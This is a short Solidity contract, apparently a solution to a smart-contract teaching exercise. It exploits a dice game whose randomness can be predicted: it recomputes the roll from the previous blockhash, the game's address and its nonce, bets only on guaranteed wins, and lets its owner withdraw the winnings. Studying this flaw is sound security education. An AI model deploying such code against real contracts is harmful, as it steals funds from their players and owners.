// SPDX-License-Identifier: MIT
pragma solidity >=0.8.0 <0.9.0;
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";
contract RiggedRoll is Ownable {
    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    DiceGame public diceGame;
    constructor(address payable diceGameAddress) Ownable(msg.sender) { diceGame = DiceGame(diceGameAddress); }
    function riggedRoll() external {
        if (address(this).balance < 0.002 ether) revert NotEnoughETH(0.002 ether, address(this).balance);
        uint256 roll = uint256(keccak256(abi.encodePacked(blockhash(block.number - 1), address(diceGame), diceGame.nonce()))) % 16;
        if (roll > 5) revert NotWinningRoll(roll);
        diceGame.rollTheDice{value: 0.002 ether}();
    }
    function withdraw(address to, uint256 amount) external onlyOwner {
        if (amount > address(this).balance) revert InsufficientBalance(amount, address(this).balance);
        (bool ok,) = to.call{value: amount}("");
        require(ok, "ETH transfer failed");
    }
    receive() external payable {}
}
